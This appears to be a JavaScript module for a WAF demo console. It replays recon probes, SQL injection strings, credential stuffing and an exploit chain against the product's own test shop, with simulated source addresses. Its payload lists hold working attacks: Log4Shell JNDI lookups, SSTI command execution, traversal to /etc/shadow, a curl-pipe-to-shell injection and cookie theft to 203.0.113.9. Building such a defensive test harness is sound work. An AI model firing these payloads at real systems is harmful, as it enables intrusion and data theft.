// The live attack: four stages plus real-user browsing, sent as real HTTP
// requests to /shop on the Sentinel edge. Used by the console's "Launch
// attack" button and by scripts/run-attack.mjs (same plan, same code).
//
// A browser has one IP address and cannot set User-Agent, so each request
// names the source address it represents (RFC 5737 / RFC 2544 ranges only)
// and its tool's user agent in X-Sim-* headers. The edge honours those only
// with the run token it issued for this run.

export const STAGES = [
  { id: 'recon', name: 'Recon', desc: 'Nikto-style scan for exposed files and admin panels' },
  { id: 'sqli', name: 'SQL injection', desc: 'sqlmap payloads against /api/products?id=' },
  { id: 'stuffing', name: 'Credential stuffing', desc: 'Leaked email:password pairs from 32 addresses' },
  { id: 'exploit', name: 'Exploit chain', desc: 'Log4Shell, SSTI, traversal and command injection from a new address' },
];

const ATTACKER = { accept: '*/*', 'accept-language': 'en', 'cache-control': 'no-cache' };
const BOT = { accept: 'application/json', 'accept-language': 'en-US,en;q=0.5', 'x-requested-with': 'XMLHttpRequest', 'content-type': 'application/json' };
const BROWSER = { accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8', 'accept-language': 'en-GB,en;q=0.9' };
const BROWSER_API = { accept: 'application/json, text/plain, */*', 'accept-language': 'en-GB,en;q=0.9', 'content-type': 'application/json' };

const NIKTO = 'Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000562)';
const SQLMAP = 'sqlmap/1.8.2#stable (https://sqlmap.org)';
const PYREQ = 'python-requests/2.31.0';
const CHROME = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const FIREFOX = 'Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0';
const SAFARI = 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1';

const RECON = ['/.env', '/.git/config', '/wp-admin/', '/wp-login.php', '/phpmyadmin/', '/backup.zip', '/backup.sql', '/admin.php',
  '/config.php.bak', '/.htaccess', '/server-status', '/actuator/env', '/.DS_Store', '/id_rsa', '/db.sql', '/.svn/entries',
  '/old/', '/test/', '/api/v1/users', '/console', '/admin/', '/robots.txt', '/sitemap.xml', '/.well-known/security.txt',
  '/cgi-bin/test.cgi', '/info.php', '/phpinfo.php', '/debug', '/.aws/credentials', '/web.config'];

const SQLI = ["1'", "1 AND 1=1", "1' AND '1'='1", "1' OR '1'='1", "1 OR 1=1-- -", "1' ORDER BY 1-- -", "1' ORDER BY 5-- -",
  "1 UNION SELECT NULL-- -", "1 UNION SELECT NULL,NULL,NULL-- -", "1' UNION SELECT username,password,3 FROM users-- -",
  "1 AND SLEEP(5)", "1' AND SLEEP(5)-- -", "1;SELECT pg_sleep(5)--", "1 AND (SELECT 1 FROM (SELECT(SLEEP(5)))a)",
  "1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))-- -", "1 AND 1=CONVERT(int,@@version)--",
  "-1' UNION ALL SELECT table_name,2,3 FROM information_schema.tables-- -", "1' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64-- -",
  "1') OR ('1'='1", "1 OR 2>1", "1' WAITFOR DELAY '0:0:5'--", "1 RLIKE (SELECT 1)"];

const PASSWORDS = ['123456', 'password1', 'qwerty123', 'iloveyou', 'Summer2024!', 'letmein', 'welcome1', 'Passw0rd', 'dragon', 'monkey123'];
const EMAILS = ['alex@novagear.shop', 'sam@novagear.shop', 'kim@novagear.shop', 'jordan.p@mail.com', 'taylor88@mail.com', 'chris.r@mail.com', 'pat.l@mail.com'];

const EXPLOITS = [
  { path: '/', ua: '${jndi:ldap://203.0.113.9:1389/Exploit}' },
  { path: '/search?q=${jndi:dns://203.0.113.9/a}' },
  { path: '/search?q={{7*7}}' },
  { path: "/search?q={{config.__class__.__init__.__globals__['os'].popen('id').read()}}" },
  { path: '/download?file=../../../../etc/passwd' },
  { path: '/download?file=..%2f..%2f..%2fetc%2fshadow' },
  { path: '/download?file=....//....//etc/passwd' },
  { path: '/api/ping?host=127.0.0.1;cat /etc/passwd' },
  { path: '/api/ping?host=127.0.0.1|id' },
  { path: '/api/ping?host=$(curl 203.0.113.9/x.sh|sh)' },
  { path: '/search?q=<script>fetch("//203.0.113.9/"+document.cookie)</script>' },
  { path: '/search?q=<img src=x onerror=alert(1)>' },
  { path: '/', ua: '() { :; }; /bin/bash -c "curl 203.0.113.9"' },
  { path: '/api/products?id=1 UNION SELECT 1,2,3' },
  { path: '/search?q=http://169.254.169.254/latest/meta-data/iam/' },
];

const SEARCH = ['jacket', 'trail runner', 'backpack 40l', 'merino', 'bottle', 'poles', 'waterproof', 'hoodie size m', "women's shell", 'gift card'];

// Deterministic pseudo-random so every run sends the same plan.
function rng(seed) { let s = seed >>> 0; return () => { s = (Math.imul(s, 1664525) + 1013904223) >>> 0; return s / 4294967296; }; }

export function buildPlan() {
  const r = rng(42);
  const plan = [];
  const add = (at, stage, role, src, ua, headers, method, path, body) => plan.push({ at, stage, role, src, ua, headers, method, path, body });

  // Real users browse for the whole run.
  const users = Array.from({ length: 8 }, (_, i) => ({ src: `198.18.0.${11 + i}`, ua: [CHROME, FIREFOX, SAFARI][i % 3] }));
  const accounts = [['alex@novagear.shop', 'correct-horse-battery'], ['sam@novagear.shop', 'blue-otter-42'], ['kim@novagear.shop', 'maple-sunrise-7']];
  users.forEach((u, i) => {
    let t = 500 + i * 400;
    let step = 0;
    while (t < 74_000) {
      const k = step % 6;
      if (k === 0) add(t, 'users', 'user', u.src, u.ua, BROWSER, 'GET', '/');
      else if (k === 1) add(t, 'users', 'user', u.src, u.ua, BROWSER, 'GET', '/search?q=' + encodeURIComponent(SEARCH[Math.floor(r() * SEARCH.length)]));
      else if (k === 2) add(t, 'users', 'user', u.src, u.ua, BROWSER, 'GET', '/product/' + (1 + Math.floor(r() * 6)));
      else if (k === 3) add(t, 'users', 'user', u.src, u.ua, BROWSER_API, 'GET', '/api/products?id=' + (1 + Math.floor(r() * 6)));
      else if (k === 4 && i < 3) {
        const [e, p] = accounts[i];
        const typo = step === 4 && i === 0; // one honest typo
        add(t, 'users', 'user', u.src, u.ua, BROWSER_API, 'POST', '/login', JSON.stringify({ email: e, password: typo ? p + 'x' : p }));
      } else add(t, 'users', 'user', u.src, u.ua, BROWSER, 'GET', '/cart');
      step++;
      t += 2600 + Math.floor(r() * 1800);
    }
  });

  // 1. Recon
  RECON.forEach((p, i) => add(3000 + i * 330, 'recon', 'attacker', '203.0.113.77', NIKTO, ATTACKER, 'GET', p));
  // 2. SQL injection (keeps going after any block, as real tools do)
  for (let i = 0; i < 44; i++) add(16_000 + i * 400, 'sqli', 'attacker', '203.0.113.77', SQLMAP, ATTACKER, 'GET', '/api/products?id=' + encodeURIComponent(SQLI[i % SQLI.length]));
  // 3. Credential stuffing
  const bots = [...Array.from({ length: 28 }, (_, i) => `198.51.100.${20 + i * 7}`), '203.0.113.201', '203.0.113.202', '192.0.2.88', '192.0.2.91'];
  for (let i = 0; i < 140; i++) {
    const body = JSON.stringify({ email: EMAILS[i % EMAILS.length], password: PASSWORDS[Math.floor(i / EMAILS.length) % PASSWORDS.length] });
    add(36_000 + i * 160, 'stuffing', 'attacker', bots[i % bots.length], PYREQ, BOT, 'POST', '/login', body);
  }
  // 4. Return from a new address with an exploit chain (same tool fingerprint)
  for (let i = 0; i < 30; i++) {
    const x = EXPLOITS[i % EXPLOITS.length];
    add(60_000 + i * 330, 'exploit', 'attacker', '192.0.2.15', x.ua || FIREFOX, ATTACKER, 'GET', x.path.replace(/ /g, '%20').replace(/"/g, '%22').replace(/</g, '%3C').replace(/>/g, '%3E').replace(/\|/g, '%7C').replace(/'/g, '%27').replace(/\{/g, '%7B').replace(/\}/g, '%7D'));
  }
  plan.sort((a, b) => a.at - b.at);
  return plan;
}

// Sends the plan on its schedule. onResult(item, status, verdict) per response.
export async function runPlan({ base, token, plan, onResult, signal, speed = 1 }) {
  const t0 = Date.now();
  const inflight = new Set();
  for (const item of plan) {
    if (signal && signal.aborted) break;
    const wait = item.at / speed - (Date.now() - t0);
    if (wait > 0) await new Promise(res => setTimeout(res, wait));
    const headers = { ...item.headers, 'x-sim-run': token, 'x-sim-source': item.src, 'x-sim-ua': item.ua, 'x-sim-role': item.role };
    if (item.method === 'GET') delete headers['content-type'];
    const p = fetch(base + '/shop' + item.path, { method: item.method, headers, body: item.body, credentials: 'omit', redirect: 'manual', signal })
      .then(r => { onResult && onResult(item, r.status, r.headers.get('x-sentinel-verdict')); return r.arrayBuffer(); })
      .catch(() => onResult && onResult(item, 0, 'error'))
      .finally(() => inflight.delete(p));
    inflight.add(p);
    if (inflight.size > 12) await Promise.race(inflight);
  }
  await Promise.all(inflight);
}
